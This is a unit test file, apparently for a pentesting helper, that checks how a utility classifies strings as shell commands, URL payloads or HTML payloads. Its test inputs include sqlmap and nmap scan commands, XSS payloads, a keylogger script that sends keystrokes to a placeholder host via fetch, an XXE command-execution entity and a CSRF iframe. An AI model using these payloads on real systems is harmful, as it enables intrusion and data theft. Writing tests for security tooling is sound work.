import { describe, it, expect } from 'vitest'
import { detectCommandType, isOpenableUrl } from '../src/utils/commandType'

describe('commandType util', () => {
  it('classifies real shell commands as shell', () => {
    expect(detectCommandType('sqlmap -u "http://x/?id=1" --dbs --batch')).toBe('shell')
    expect(detectCommandType('nmap --script vuln -p 80,443 10.0.0.1')).toBe('shell')
    expect(detectCommandType('curl -s "http://x/?q=<script>"')).toBe('shell')
    expect(detectCommandType('')).toBe('shell')
    expect(detectCommandType(null)).toBe('shell')
  })

  it('classifies URL payloads as url', () => {
    expect(detectCommandType('[TARGET_URL]?input=<script>alert(document.domain)</script>')).toBe('url')
    expect(detectCommandType('http://10.0.0.1/app?input=<img src=x onerror=alert(1)>')).toBe('url')
    expect(detectCommandType('https://lab.local/search?q=XSS_PROBE')).toBe('url')
  })

  it('classifies HTML/XML/JS fragments as html payloads', () => {
    expect(detectCommandType('<img src=x onerror="fetch(\'http://x/\')">')).toBe('html')
    expect(detectCommandType('<script>document.onkeypress=e=>fetch(\'http://x/log\')</script>')).toBe('html')
    expect(detectCommandType('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>')).toBe('html')
    expect(detectCommandType('<!-- poc.html -->\n<iframe src="http://x/action"></iframe>')).toBe('html')
  })

  it('isOpenableUrl only accepts absolute http(s) URLs', () => {
    expect(isOpenableUrl('http://10.0.0.1/app?id=1')).toBe(true)
    expect(isOpenableUrl('https://lab.local/search?q=x')).toBe(true)
    expect(isOpenableUrl('[TARGET_URL]?input=<script>')).toBe(false)
    expect(isOpenableUrl('<img src=x>')).toBe(false)
    expect(isOpenableUrl('curl http://x')).toBe(false)
    expect(isOpenableUrl('')).toBe(false)
    expect(isOpenableUrl(null)).toBe(false)
  })
})
